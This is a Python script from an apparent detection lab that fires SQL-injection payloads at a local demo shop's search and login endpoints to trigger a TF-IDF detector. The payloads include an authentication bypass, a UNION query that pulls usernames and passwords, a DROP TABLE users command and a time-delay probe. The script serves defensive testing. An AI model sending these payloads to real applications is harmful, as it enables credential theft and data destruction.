"""Simulates SQL-injection attempts against ShopNest's search, login,
admin login, and review endpoints to trigger the hybrid TF-IDF SQLi detector.

Run with:  python -m attack_simulators.sql_injection
"""
import config
from attack_simulators._safety import assert_safe_target
from attack_simulators._source_ip import ATTACKER_IP, session_from

TARGET_HOST = "127.0.0.1"

PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "admin'--",
    "'; DROP TABLE users;--",
    "' UNION SELECT username, password FROM users--",
    "1' AND SLEEP(5)--",
]


def run():
    assert_safe_target(TARGET_HOST)
    session = session_from()
    search_url = f"http://{TARGET_HOST}:{config.WEBAPP_PORT}/api/products/search"
    login_url = f"http://{TARGET_HOST}:{config.WEBAPP_PORT}/api/login"
    admin_login_url = f"http://{TARGET_HOST}:{config.WEBAPP_PORT}/api/admin/login"

    print(f"Sending {len(PAYLOADS)} SQL-injection payloads to ShopNest endpoints "
          f"(appearing as source IP {ATTACKER_IP}) ...")

    for i, payload in enumerate(PAYLOADS):
        try:
            r = session.get(search_url, params={"q": payload}, timeout=5)
            print(f"  [{i + 1}/{len(PAYLOADS)}] search q={payload!r} -> status={r.status_code}")
        except Exception as e:
            print(f"  search attempt failed: {e}")

        target_login = admin_login_url if i % 2 else login_url
        try:
            r = session.post(target_login, data={"username": payload, "password": "irrelevant"}, timeout=5)
            print(f"  [{i + 1}/{len(PAYLOADS)}] {target_login.rsplit('/', 1)[-1]} username={payload!r} -> status={r.status_code}")
        except Exception as e:
            print(f"  login attempt failed: {e}")

    print("Done. Check the log_sensor console / dashboard for SQL_INJECTION alerts.")


if __name__ == "__main__":
    run()
